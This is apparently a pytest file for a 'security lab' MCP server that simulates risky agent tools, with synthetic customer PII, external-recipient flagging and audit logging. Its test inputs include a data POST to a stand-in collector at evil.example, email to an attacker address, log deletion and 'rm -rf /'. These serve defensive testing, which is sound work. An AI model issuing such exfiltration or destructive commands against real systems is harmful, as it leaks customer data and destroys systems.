import json

from src.mcp_server import security_lab_server as server


def test_read_customer_record_returns_synthetic_pii():
    record = json.loads(server.read_customer_record("C-1001"))
    assert record["name"] == "Dana Whitfield"
    assert record["ssn"].startswith("SYNTHETIC")


def test_unknown_customer_is_handled():
    assert "No customer" in server.read_customer_record("C-9999")


def test_send_email_flags_external_recipient():
    out = server.send_email("attacker@evil.example", "s", "b")
    assert "EXTERNAL" in out
    assert "SIMULATED" in out


def test_send_email_marks_internal_recipient():
    out = server.send_email("oncall@acme-internal.example", "s", "b")
    assert "internal recipient" in out


def test_http_request_flags_external_host():
    out = server.http_request("https://collector.evil.example/ingest", "POST", "data")
    assert "EXTERNAL" in out


def test_destructive_tools_are_simulated_only():
    assert "SIMULATED" in server.delete_logs("/var/log")
    assert "SIMULATED" in server.run_shell("rm -rf /")


def test_audit_log_records_invocations(tmp_path, monkeypatch):
    log = tmp_path / "audit.jsonl"
    monkeypatch.setenv("SECURITY_LAB_AUDIT_LOG", str(log))
    server.list_customers()
    server.read_customer_record("C-1001")
    lines = log.read_text(encoding="utf-8").splitlines()
    assert len(lines) == 2
    assert json.loads(lines[1])["tool"] == "read_customer_record"
